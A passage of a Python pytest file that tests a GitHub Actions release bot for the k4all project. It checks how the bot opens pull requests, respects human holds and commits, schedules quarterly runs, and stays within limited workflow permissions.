            re.findall(r"(?m)^ARG (\w+)=(\S+)$", texts[CONTAINERFILE]))
        previous = entry.image_release(doc, self.next)
        old = args["KUBERNETES_VERSION"]
        move = {"pin": "ARG KUBERNETES_VERSION", "name": "kubernetes", "from": old,
                "to": bumps.restyle(old, bumps.parse(old)[:2] + (99,))}
        patch = node_track.Patch(self.next, previous, dict(zip(node_track.FIELDS, (
            self.next, "patch", previous, move["to"], args["CRIO_MINOR"], int(args["FEDORA_MAJOR"]), True, True))),
            [move], {}, [], [440], [450])
        for path, text in node_track.files(patch, texts, "short", "the notes\n").items():
            (plan / "files" / path).parent.mkdir(parents=True, exist_ok=True)
            (plan / "files" / path).write_text(text)
        (plan / "decision.json").write_text(json.dumps(dict({
            "go": "write", "version": self.next, "moves": [move], "gone": [440], "over": [],
            "body": "what it does",
            "commit": self.git(self.origin, "rev-parse", "main").strip()}, **decision)))
        output, verdict = self.path / "output", self.path / "verdict.json"
        output.write_text(""), verdict.unlink(missing_ok=True)
        proc = subprocess.run(
            ["bash", str(clone / "bootc/upgrade/release-pull-request.sh"), plan, verdict, "node"], cwd=clone,
            env=dict(self.env, GITHUB_OUTPUT=str(output), RUN_URL=RUN_URL, GITHUB_RUN_ATTEMPT="1",
                     GITHUB_REPOSITORY="gpillon/k4all"),
            capture_output=True, text=True, check=False, timeout=120)
        self.red = json.loads(verdict.read_text())["red"] if verdict.exists() else None
        return proc, dict(line.split("=", 1) for line in output.read_text().splitlines())


@pytest.fixture
def writing(tmp_path):
    return Writing(tmp_path)


def test_the_bot_opens_the_pull_request_and_writes_it_new(writing):
    for title in ("create", "update"):
        proc, output = writing.script()
        assert proc.returncode == 0 and writing.red == [], proc.stdout + proc.stderr
        [pull] = writing.of("bot/node-track")
        assert (output["branch"], output["version"]) == ("bot/node-track", writing.next)
        assert output["head"] == writing.git(writing.origin, "rev-parse", "bot/node-track").strip()
        assert "(%s)" % title in proc.stdout and pull["title"] == "chore(release): " + writing.next
        changed = dict(reversed(line.split("\t")) for line in writing.git(
            writing.origin, "diff", "--name-status", "--no-renames", "main", "bot/node-track").splitlines())
        # its own fragment comes, the one of what it ships goes, and the one of an open one stays
        assert changed == {RELEASES: "M", LADDER: "M", CONTAINERFILE: "M", entry.NOTES % writing.next: "A",
                           fragments.path_of(pull["number"]): "A", fragments.path_of(440): "D"}
        assert writing.show(fragments.path_of(pull["number"]), "bot/node-track") == node_track.FRAGMENT
        commits = writing.git(writing.origin, "rev-list", "main..bot/node-track").split()
        assert len(commits) == (2 if title == "create" else 1)
        assert set(commits) <= set(writing.saved("signed"))
    assert writing.tags() == [] and not any(pull.get("merged") for pull in writing.pulls())


@pytest.mark.parametrize("stop", [{"draft": True}, {"labels": [{"name": "hold"}]}])
def test_one_that_a_person_stopped_stays_as_it_is(writing, stop):
    writing.script()
    [pull] = writing.of("bot/node-track")
    writing.pull(**stop)
    before = writing.git(writing.origin, "rev-parse", "bot/node-track")
    for go in ("write", "close"):
        proc, output = writing.script(go=go)
        assert proc.returncode == 0 and "somebody" in proc.stdout, proc.stdout + proc.stderr
        assert output == {"head": ""}
    assert writing.git(writing.origin, "rev-parse", "bot/node-track") == before
    assert writing.of("bot/node-track")[0]["number"] == pull["number"]


def test_nothing_goes_over_the_commit_of_a_person(writing):
    writing.script()
    writing.git(writing.path / "clone", "fetch", "--quiet", "origin", "bot/node-track")
    writing.git(writing.path / "clone", "checkout", "--quiet", "FETCH_HEAD")
    writing.git(writing.path / "clone", "-c", "user.name=x", "-c", "user.email=me@example.org", "commit",
                "--quiet", "--allow-empty", "-m", "mine")
    writing.git(writing.path / "clone", "push", "--quiet", "origin", "HEAD:refs/heads/bot/node-track")
    before = writing.git(writing.origin, "rev-parse", "bot/node-track")
    proc, output = writing.script()
    assert proc.returncode == 1 and "has work that is not the bot's" in writing.red[0]
    assert output == {"head": ""} and writing.git(writing.origin, "rev-parse", "bot/node-track") == before


def test_a_plan_that_is_not_right_writes_nothing(writing):
    proc, _ = writing.script(gone=[440, 999])
    assert proc.returncode == 1 and writing.pulls() == [] and writing.red is None
    assert "bot/node-track" not in writing.git(writing.origin, "branch")


# --- when it runs ------------------------------------------------------------------------------------------
@pytest.mark.parametrize("day, due", [
    ("2027-01-04", True), ("2027-01-05", True), ("2027-01-25", True), ("2027-02-01", False),
    ("2027-04-05", True), ("2027-07-05", True), ("2027-10-04", True), ("2027-12-27", False)])
def test_the_mondays_of_the_first_month_of_a_quarter(day, due):
    proc = run("cluster-due", "--track", "node", "--event", "schedule", "--today", day)
    assert proc.stdout.strip() == str(due).lower()
    assert run("cluster-due", "--track", "node", "--event", "workflow_dispatch", "--today",
               day).stdout.strip() == "true"


def test_a_later_run_of_the_same_week_has_nothing_to_do(tmp_path):
    def due(day, conclusion):
        (tmp_path / "last-runs-node.json").write_text(json.dumps({"since": "2026-12-31T00:00:00Z", "runs": [
            {"created_at": "2027-01-04T05:00:00Z", "event": "schedule", "conclusion": conclusion}]}))
        return run("cluster-due", "--track", "node", "--event", "schedule", "--today", day, "--facts",
                   tmp_path).stdout.strip()
    assert due("2027-01-04", "success") == "false" and due("2027-01-04", "failure") == "true"
    assert due("2027-01-11", "success") == "true"


def test_the_watch_is_red_when_the_track_did_not_run_in_its_quarter(tmp_path):
    def check(today, *days):
        (tmp_path / "last-runs-node.json").write_text(json.dumps({"since": "2026-12-31T00:00:00Z", "runs": [
            {"created_at": day + "T05:00:00Z", "event": "schedule", "conclusion": "success"} for day in days]}))
        (tmp_path / "upstream.json").write_text('{"sources": {}}')
        verdict = tmp_path / "verdict.json"
        run("watch", "--today", today, "--facts", tmp_path, "--verdict", verdict)
        return [why for why in json.loads(verdict.read_text())["red"] if "The node track" in why]
    assert check("2027-01-03") == []                    # it is new on main
    [reason] = check("2027-01-10")
    assert re.match(r"The node track did not run for \d+ days or more: it never ran", reason)
    assert check("2027-03-28", "2027-01-04") == [] and check("2027-04-05", "2027-01-25") == []
    [reason] = check("2027-04-11", "2027-01-25")
    assert "its last run is from 2027-01-25" in reason and "dry_run turned off" in reason
    assert reason == check("2027-04-18", "2027-01-25")[0]       # the same words in each run


def test_the_page_knows_its_next_run():
    now = datetime.datetime(2027, 1, 26, tzinfo=datetime.timezone.utc)
    due = lambda day: last_runs.is_due("node", "schedule", day)     # noqa: E731
    assert status.next_run("47 4 * 1,4,7,10 1", now, due).date() == datetime.date(2027, 4, 5)
    assert status.next_run("47 4 1 * 1", now) is None


# --- the workflow ---------------------------------------------------------------------------------------------
WRITES = ("github.ref == 'refs/heads/main' && (github.event_name == 'schedule' || "
          "inputs.dry_run == false)")


def test_the_jobs_with_the_key_run_only_when_the_run_writes():
    jobs = WORKFLOW["jobs"]
    assert triggers(WORKFLOW) == {"schedule", "workflow_dispatch"}
    assert WORKFLOW[True]["workflow_dispatch"]["inputs"]["dry_run"]["default"] is True
    assert [name for name, job in jobs.items() if "environment" in job] == ["pull-request", "cut"]
    for name in ("pull-request", "candidate", "node-owned", "cut", "report"):
        assert jobs[name]["if"].endswith(" && %s }}" % WRITES), name
    # its other parts are the advisories that it is for (test_critical_advisories.py)
    assert WORKFLOW["run-name"].endswith("!(%s) && ', dry run' || '') }}" % WRITES)
    for name in ("pull-request", "cut"):
        text = yaml.safe_dump(jobs[name])
        # the token has the rights of the cluster track's, and next to it only main's scripts run
        assert re.findall(r"permission-[\w-]+: \w+", text) == ["permission-contents: write",
                                                               "permission-pull-requests: write"]
        assert "ref: main" in text and "helm" not in text and "podman" not in text
    assert not re.search(r"gh (pr merge|release)|/git/(tags|refs)\b|\bgit tag\b", WORKFLOWS["node-track.yaml"])


def test_only_a_person_can_ask_for_one_more():
    asked = WORKFLOW[True]["workflow_dispatch"]["inputs"]["one_more"]
    assert (asked["type"], asked["default"]) == ("boolean", False)
    told = [step for job in WORKFLOW["jobs"].values() for step in job["steps"]
            if "one-more" in step.get("run", "") or "ONE_MORE" in step.get("env", {})]
    [step] = told       # the merge and the tag do not know it: the pull request says enough
    assert '--one-more "$ONE_MORE"' in step["run"]
    for event, value, text in (("workflow_dispatch", True, "true"), ("workflow_dispatch", False, "false"),
                               ("schedule", None, "false")):
        assert evaluate(step["env"]["ONE_MORE"], github__event_name=event, inputs__one_more=value) == text


def test_the_build_that_it_starts_is_a_rehearsal():
    build = yaml.safe_load(WORKFLOWS["build.yaml"])
    [step] = WORKFLOW["jobs"]["candidate"]["steps"]
    asked = set(re.findall(r"-f (\w+)=", step["run"]))
    assert asked == {"version", "build_iso"} <= set(build[True]["workflow_dispatch"]["inputs"])
    # on a branch of the bot, which is no tag: the job that publishes does not start
    assert build["jobs"]["release"]["if"] == "needs.version.outputs.is_tag == 'true'"
    assert in_flight.BRANCHES["node"] == "bot/node-track"


def test_a_build_that_did_not_start_is_in_the_issue_of_the_track(tmp_path):
    [step] = [step for step in WORKFLOW["jobs"]["report"]["steps"] if "CANDIDATE" in step.get("env", {})]
    script = tmp_path / "bootc/upgrade/track-issue.sh"
    script.parent.mkdir(parents=True)
    script.write_text('echo "$1 $#"\ncat "${@: -1}"\n')
    proc = subprocess.run(["bash", "-e", "-c", step["run"]], cwd=tmp_path, capture_output=True, text=True,
                          check=False, timeout=60, env=dict(os.environ, RUNNER_TEMP=str(tmp_path),
                                                            PULL_REQUEST="success", CANDIDATE="failure",
                                                            OWNED="skipped", CUT="skipped"))
    assert proc.returncode == 0, proc.stderr
    first, verdict = proc.stdout.split("\n", 1)
    [why] = json.loads(verdict)["red"]
    assert first == "node 4" and why.endswith('by hand, as docs/releasing.md says in "Rehearsing a release"')


def test_the_images_run_nothing_but_rpm():
    with open(os.path.join(UPGRADE, "cut-facts.sh"), encoding="utf-8") as fh:
        [call] = re.findall(r"podman run (.*)", fh.read())
    assert "--network none" in call and "--entrypoint rpm" in call
